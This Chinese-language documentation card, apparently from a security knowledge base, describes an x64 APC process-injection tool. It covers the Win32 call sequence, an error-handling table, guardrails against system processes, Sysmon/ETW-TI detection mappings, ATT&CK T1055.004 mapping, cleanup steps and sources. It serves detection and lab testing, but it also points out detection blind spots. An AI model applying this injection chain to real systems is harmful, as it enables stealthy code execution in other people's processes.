正常链路（默认 `rw-then-rx`）：解析命令行/配置并四层合并 → 读取 `<SHELLCODE_FILE>` 并检查 1 B–16 MiB → `OpenProcess(0x1028)`（`openprocess.ok`）→ `QueryFullProcessImageNameW` 基名护栏通过 → `IsWow64Process2` 校验注入端与目标有效机器类型均为 `0x8664`（`arch.ok`）→ `OpenThread(0x810)` 并检查 `GetProcessIdOfThread == <TARGET_PID>`（`openthread.ok`）→ [可选 `thread.probe`] → `VirtualAllocEx(NULL, size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)`（`alloc.ok`）→ `WriteProcessMemory` 核对 `written == size`（`write.ok`）→ `VirtualProtectEx(PAGE_EXECUTE_READ)` 并取回旧保护 `0x04`（`protect.ok`）→ `FlushInstructionCache`（`flush.ok` 或 `flush.warn`）→ `QueueUserAPC(base, hThread, base)` 返回非 0（`apc.queued`）→ `disarm()` 保留远程页（`cleanup.keep`）→ 句柄由守卫关闭，退出 0。`rwx` 模式跳过 `VirtualProtectEx`（`protect.skip`），其余相同。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess`/`OpenThread`/内存 API/`QueueUserAPC` 返回 `ERROR_ACCESS_DENIED(5)`，含普通用户打开高完整性进程、目标 PPL/受保护进程或线程 DACL 未授予 `THREAD_SET_CONTEXT`） | 记 `openprocess.fail`/`openthread.fail`/`alloc.fail`/`write.fail`/`protect.fail`/`apc.queue_fail`；若已分配远程页则 `VirtualFreeEx(MEM_RELEASE)` 并记 `cleanup.freed`；关闭句柄退出；不做绕过 | 4 | `E_PERM` |
| PID/TID 非法：命令行 `--pid 0/4/当前进程`、`--tid 0/当前线程`、非十进制、未知参数、非法 `--mode`/`--wait-ms`/`log_level`、路径超 260 字符 | 配置合并后校验阶段拒绝，不打开进程/线程 | 1 | `E_ARG`（`fatal`） |
| 环境变量 `CSKF_TARGET_PID`/`CSKF_TID` 非十进制 | 环境变量数字解析失败（D02 第 3.2 节） | 3 | `E_VERIFY`（`fatal`） |
| 系统关键进程护栏命中（`System`/PID 4、`smss.exe`、`csrss.exe`、`lsass.exe`、`svchost.exe` 等） | `QueryFullProcessImageNameW` 取基名后匹配拒绝名单，记 `guard.critical`；未分配内存、未打开线程 | 1 | `E_ARG` |
| 位数不匹配：非 x64 构建、目标为 WOW64/32 位/其他架构 | `IsWow64Process2` 校验有效机器类型，记 `arch.fail`；未打开线程、未分配内存 | 3 | `E_VERIFY` |
| `OpenThread` 返回 `ERROR_INVALID_HANDLE(6)`（TID 不存在或线程已退出） | 记 `openthread.fail`，未分配内存 | 1 | `E_NOT_FOUND` |
| `GetProcessIdOfThread` 与 `<TARGET_PID>` 不一致（TID 复用） | 记 `thread.pid_mismatch`，立即关闭线程句柄，不入队 | 3 | `E_VERIFY` |
| `<SHELLCODE_FILE>` 不存在（`ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`） | `payload.load` 记错误，未打开进程 | 1 | `E_NOT_FOUND` |
| `<SHELLCODE_FILE>` 为空或超过 16 MiB | `GetFileSizeEx` 后直接拒绝，未打开进程 | 3 | `E_VERIFY` |
| `<SHELLCODE_FILE>` 读取被拒（`ERROR_ACCESS_DENIED`）或读取 I/O 错误/并发截断 | `payload.load` 记错误，未打开进程 | 4 或 2 | `E_PERM` / `E_INTERNAL` |
| `VirtualAllocEx` 失败：非权限错误（如 ACG 目标拒绝动态代码、内存不足） | 记 `alloc.fail`，关闭进程句柄 | 2 | `E_INTERNAL` |
| `WriteProcessMemory` 失败或短写 | 失败记 `write.fail` 并 `VirtualFreeEx`；短写归 3，其他非权限错误归 2 | 3 或 2 | `E_VERIFY` / `E_INTERNAL` |
| `VirtualProtectEx` 失败（仅 `rw-then-rx`） | 页保持 `PAGE_READWRITE` 且不可执行，记 `protect.fail` 并 `VirtualFreeEx`，不入队，不降级为在 RW 页上执行 | 4（拒绝）或 2 | `E_PERM` / `E_INTERNAL` |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn`，继续 `QueueUserAPC` | 不改变主流程 | `WARN`，`E_OK` |
| `QueueUserAPC` 返回 0：`ERROR_GEN_FAILURE(31)`（目标线程正在终止）或其他非权限错误 | 记 `apc.queue_fail` 并 `VirtualFreeEx`，关闭句柄 | 2 | `E_INTERNAL` |
| 目标线程永不进入可告警等待 | 全部调用成功，日志停在 `apc.queued`（及可选 `apc.wait_timeout`）；APC 留在目标线程队列直到线程退出，无代码执行 | 0 | `E_OK`（`WARN`）；判读为未投递而非报错 |
| `--wait-ms` 超时但线程仍存活（`WAIT_TIMEOUT`） | 记 `apc.wait_timeout` WARN；入队已成功，不视为失败，也不释放远程页 | 0 | `E_OK`（`WARN`） |
| `--wait-ms` 等待到线程终止（`WAIT_OBJECT_0`） | `GetExitCodeThread` 读取退出码并记 `thread.exited`；非 0 记 WARN，可能是桩主动退出也可能是访问冲突，远程侧无法区分；远程页仍有意保留 | 0 | `E_OK` |
| `--probe-alertable` 中 `GetThreadContext` 失败 | 记 `thread.probe` WARN 与错误号，不影响入队 | 不改变主流程 | `WARN`，`E_OK` |
| 成功入队后的远程页 | `disarm()` 后有意不调用 `VirtualFreeEx`，记 `cleanup.keep`；结束时目标中保留 `MEM_PRIVATE` 可执行页与待投递 APC，需销毁测试进程或恢复快照回收 | — | `cleanup.keep` |
| 配置文件错误 | 显式 `--config` 不存在或不可读退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；未知字段忽略并只记一次计数 WARN | 1/3 | `E_ARG`/`E_JSON`/`E_VERIFY` |
| `--selftest` | 只做参数/配置合并、桩读取与日志 JSON 行自检，不调用 `OpenProcess`/`OpenThread`/`QueueUserAPC`，退出 0 | 0 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与核对，未在真实 Sysmon、ETW-TI 或 EDR 环境采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族：机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 10（ProcessAccess）**：本卡 `OpenProcess(0x1028)` 会产生一条 `SourceImage` 为本卡工具、`TargetImage` 为 `<TARGET_PID>` 自建测试进程的事件，字段含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。`0x1028` = `PROCESS_VM_OPERATION`(0x8) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000)，即库内常提的 `0x28` 注入组合加一个查询位，**不含** `PROCESS_CREATE_THREAD`(0x2)，也非 `0x1F0FFF`/`0x1FFFFF` 高掩码；只按高掩码匹配的规则会漏报。`OpenThread` 的请求不体现在 Sysmon 10（该事件记录进程句柄访问），需靠句柄审计或 EDR/ETW-TI 的 `NtOpenThread` 覆盖。库内 [模块化Sysmon检测配置-olafhartong/原文/10_process_access](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access/) 提供 `SourceImage`、`TargetImage`、`GrantedAccess` 与 `CallTrace` 过滤方向（如 `include_possible_dll_injection.xml`、`include_lsass_access.xml`）。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 ID 7（ImageLoad）**：正常路径**均不产生**。本卡不调用 `CreateRemoteThread`/`NtCreateThreadEx`，也不加载 DLL，shellcode 位于匿名私有内存；库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 与 [T1055 子技术对照](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 均指出 `QueueUserAPC` 不直接生成 Sysmon 8，需靠事件 10、APC/线程遥测与内存扫描关联。事件 8 缺失不能证明没有注入；配置参考 [8_create_remote_thread](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/)。
- **APC 与线程上下文遥测**：ETW-TI（`Microsoft-Windows-Threat-Intelligence`）可暴露 `NtQueueApcThread`/`NtQueueApcThreadEx` 与 `NtOpenThread`，并常与同一源进程的 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`（仅 `rw-then-rx`）同时间窗出现；受保护提供程序需专用消费者或 EDR 驱动，普通 ETW 会话默认收不到，不能当作默认可见。本卡**不调用** `SuspendThread`/`GetThreadContext`（除非显式 `--probe-alertable` 做只读采样）/`SetThreadContext`/`ResumeThread`，因此 `NtSetContextThread` 不应出现；若日志里出现 `GetThreadContext`，对应 `--probe-alertable` 的只读探测。`OpenThread` 请求 `THREAD_SET_CONTEXT` 是 `QueueUserAPC` 的权限前提，不等于改写了线程上下文。目标线程执行 APC 后原可告警等待返回 `WAIT_IO_COMPLETION`(0x80)，纯从外部难以直接观测；若靶进程自身记录等待返回值可作辅助证据。Sysmon 10 对 `0x1028` 与 `THREAD_SET_CONTEXT` 组合的命中率、APC 相关规则阈值：**写卡时回填**。
- **内存页属性与扫描**：对目标执行只读 `VirtualQueryEx`（需 `PROCESS_QUERY_INFORMATION`/`PROCESS_VM_READ`）可见 `MEM_COMMIT` + `MEM_PRIVATE` 的匿名区域：`rw-then-rx` 写入期为 `PAGE_READWRITE`(0x04)，改保护后为 `PAGE_EXECUTE_READ`(0x20)；`rwx` 模式为 `PAGE_EXECUTE_READWRITE`(0x40)。该页不对应任何 `MEM_IMAGE` 模块，不属于 PEB 模块列表；因成功入队后本卡有意保留，页存在时间为「分配后至测试进程终止」，比立即释放的远程线程方案更易被内存扫描命中。页属性与 ETW-TI 事件的逐字段关联阈值：**写卡时回填**。
- **目标侧与工具侧辅助事件**：若自备桩触发异常且目标未处理，可见 Sysmon 5（ProcessTerminated）、Windows Application 日志 Application Error 1000 及 WER 记录；若开启 WER LocalDumps，转储中可见私有可执行页与 `KiUserApcDispatcher` 调用栈（含 `SleepEx`/`WaitForSingleObjectEx` 等可告警等待帧）。工具进程启动可见 Sysmon 1 / 安全日志 4688，`CommandLine` 含 `--pid`、`--tid`、`--mode`、`--probe-alertable` 等参数；工具不写注册表、服务、计划任务，也不建立网络连接。
- **ATT&CK 映射**：主映射 `T1055`（Process Injection，基类）与 `T1055.004`（APC Injection；库内 [T1055 子技术对照第 4 节](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [AtomicRedTeam T1055.004](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/T1055.004.md) 均将 `QueueUserAPC`/`NtQueueApcThreadEx` 归到 `T1055.004`）。**`T1055.003`（Thread Execution Hijacking）不适用于本卡**：官方定义是挂起并改写已有线程上下文，本卡不改写上下文；交接清单行 R-C2X-17 所写的 `T1055.003` 与官方子技术定义存在偏差，需维护者核对后回填。本卡到 D15/D16 检测映射的逐条规则 ID：**写卡时回填**。

## 清理与回滚

- 回收远程内存与待投递 APC：成功入队后程序有意保留目标进程内的私有可执行页与 APC 队列项，不能对正在等待投递的代码页调用 `VirtualFreeEx`，也没有从外部撤销已排队用户态 APC 的 Win32 接口。唯一可靠回收方式是结束已确认的自建测试进程：`taskkill /PID <TARGET_PID> /F`（或 PowerShell `Stop-Process -Id <TARGET_PID> -Force`）；进程终止后其地址空间与未投递 APC 由系统回收。若工具在 `QueueUserAPC` 之前失败，远程页已由 `VirtualFreeEx(MEM_RELEASE)` 释放，句柄已关闭，可用 `Get-Process -Id <TARGET_PID>` 复核目标仍存活。
- 不按映像名批量结束进程；最稳妥的恢复方式是直接关闭隔离虚拟机并还原测试前快照。若 `--wait-ms` 观察到目标线程异常退出，说明桩可能导致目标崩溃，同样按结束测试进程或恢复快照处理。
- 删除测试文件与日志：删除隔离机 `C:\CSKF\lab\` 下的自备桩文件（如 `stub.bin`）、本卡编译产物 `QueueUserAPC注入.exe` 与 `.obj`、临时配置 `cskf.json` 及重定向的 `stderr` 日志文件；确认工作目录与仓库中只保留本卡 Markdown，不含二进制、日志与测试脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_TID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_TID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>`）或恢复快照，删除采集到的 evtx 副本与转储文件；恢复后核对测试进程与本卡工具不存在、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-17 需求行、使用说明与完成标准（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-17 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族：机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：APC 注入调用链、Sysmon/ETW-TI 观测点与盲区。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [模块化Sysmon检测配置-olafhartong/原文](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/README.md)：事件 8/10 字段名与过滤配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[AtomicRedTeam T1055.004](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/T1055.004.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：子技术编号核对与检测规则方向。

### 官方文档与标准（取得日期 2026-12-22）

| 来源（标题 / 发布者） | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- |
| QueueUserAPC function / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc> | Windows SDK 10.0.22621 对应文档 | 签名 `QueueUserAPC(pfnAPC, hThread, dwData)`；`THREAD_SET_CONTEXT`；返回非 0 仅表示入队；FIFO 投递、等待返回 `WAIT_IO_COMPLETION`；可告警等待 API 列表；线程启动前排队则启动时调用；线程终止时 APC 丢失、正在终止时返回 `ERROR_GEN_FAILURE(31)`；不推荐跨进程与跨位数排队；`Kernel32.lib` |
| Asynchronous Procedure Calls / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls> | Windows SDK 10.0.22621 对应文档 | 用户态 APC 必须处于可告警状态才运行；每线程独立 APC 队列；等待在入队前满足时 APC 仍保留到下次可告警等待；线程池线程不适合 APC |
| OpenProcess / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> | Windows SDK 10.0.22621 对应文档 | `dwDesiredAccess` 按安全描述符检查；PID 0 返回 `ERROR_INVALID_PARAMETER`，System/CSRSS 返回 `ERROR_ACCESS_DENIED`；用完 `CloseHandle` |
| OpenThread / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openthread> | Windows SDK 10.0.22621 对应文档 | `dwDesiredAccess` 与 `THREAD_SET_CONTEXT` 等权限位；返回线程句柄供 `QueueUserAPC` 使用；失败用 `GetLastError` |
| VirtualAllocEx / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> | Windows SDK 10.0.22621 对应文档 | 需 `PROCESS_VM_OPERATION`；`MEM_COMMIT`/`MEM_RESERVE` 与 `flProtect`；生成代码后调用方负责 `FlushInstructionCache` |
| WriteProcessMemory / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> | Windows SDK 10.0.22621 对应文档 | 需 `PROCESS_VM_WRITE` 与 `PROCESS_VM_OPERATION`；区域须整体可访问；`lpNumberOfBytesWritten` 输出实际写入字节数 |
| VirtualProtectEx / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | Windows SDK 10.0.22621 对应文档 | 需 `PROCESS_VM_OPERATION`；`lpflOldProtect` 取回旧保护；改可执行后需刷新指令缓存 |
| FlushInstructionCache / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | Windows SDK 10.0.22621 对应文档 | 修改/生成代码后刷新指令缓存；失败返回 0 |
| VirtualFreeEx / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualfreeex> | Windows SDK 10.0.22621 对应文档 | `MEM_RELEASE` 时 `dwSize=0` 且 `lpAddress` 为原分配基址；需 `PROCESS_VM_OPERATION` |
| IsWow64Process2 / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | Windows SDK 10.0.22621 对应文档 | 需 `PROCESS_QUERY_INFORMATION` 或 `PROCESS_QUERY_LIMITED_INFORMATION`；非 WOW64 时 `pProcessMachine=IMAGE_FILE_MACHINE_UNKNOWN`，由 `pNativeMachine` 给出本机架构；Windows 10 1709+ |
| GetThreadContext / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getthreadcontext> | Windows SDK 10.0.22621 对应文档 | 需 `THREAD_GET_CONTEXT`；`CONTEXT.ContextFlags` 指定 `CONTEXT_CONTROL` 读取 `Rip`；仅作运行线程快照 |
| GetThreadTimes / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getthreadtimes> | Windows SDK 10.0.22621 对应文档 | 需 `THREAD_QUERY_INFORMATION`；返回创建/退出/内核/用户时间（本卡探测仅记录提示，不据此断定可告警状态） |
| QueryFullProcessImageNameW / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queryfullprocessimagenamew> | Windows SDK 10.0.22621 对应文档 | 需 `PROCESS_QUERY_INFORMATION` 或 `PROCESS_QUERY_LIMITED_INFORMATION`；返回进程完整映像路径 |
| GetProcessIdOfThread / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getprocessidthread> | Windows SDK 10.0.22621 对应文档 | 需 `THREAD_QUERY_INFORMATION` 或 `THREAD_QUERY_LIMITED_INFORMATION`；返回线程所属进程 PID |
| Memory Protection Constants / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants> | Windows SDK 10.0.22621 对应文档 | `PAGE_READWRITE`(0x04)、`PAGE_EXECUTE_READ`(0x20)、`PAGE_EXECUTE_READWRITE`(0x40) |
| Process Security and Access Rights / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | Windows SDK 10.0.22621 对应文档 | 进程访问权限位与 Protected Processes 限制 |
| Thread Security and Access Rights / Microsoft | <https://learn.microsoft.com/en-us/windows/win32/procthread/thread-security-and-access-rights> | Windows SDK 10.0.22621 对应文档 | `THREAD_GET_CONTEXT`(0x8)、`THREAD_SET_CONTEXT`(0x10)、`THREAD_QUERY_INFORMATION`(0x40)、`THREAD_QUERY_LIMITED_INFORMATION`(0x800)、`SYNCHRONIZE`(0x100000) |
| Sysmon events / Microsoft | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | Sysmon v15.31（2026-12-15） | 事件 7 ImageLoad、8 CreateRemoteThread、10 ProcessAccess、25 ProcessTampering；事件须按链关联 |
| Sysmon / Microsoft Sysinternals | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | v15.31（2026-12-15） | 事件 8 的 `StartAddress`/`StartModule`/`StartFunction`、事件 10 噪声与过滤建议；完整字段用 `sysmon64 -s` 查看 |
| MITRE ATT&CK：T1055 / T1055.003 / T1055.004 / MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> 、<https://attack.mitre.org/techniques/T1055/003/> 、<https://attack.mitre.org/techniques/T1055/004/> | 在线版本（2026-12-22 核对） | `T1055` 基类；`T1055.003` 为 Thread Execution Hijacking（改写线程上下文）；`T1055.004` 为 APC Injection（`QueueUserAPC`/`NtQueueApcThreadEx`） |

未在官方文档中取得稳定结论的事项：Sysmon 8/10 完整字段列表官方页面只给部分字段并提示用 `sysmon64 -s` 查看；本卡未做实机编译、注入或事件采集，`--probe-alertable` 的 ±512 字节窗口启发式命中率、ACG/PPL 目标上各 API 的具体返回码、以及 Sysmon/EDR 对 `0x1028` 与 `THREAD_SET_CONTEXT` 的实际检出率均需在隔离靶场回填，证据状态保持「文档核对」。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写，MIT）。文中引用的 Microsoft 产品名称、API 名称、事件编号、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
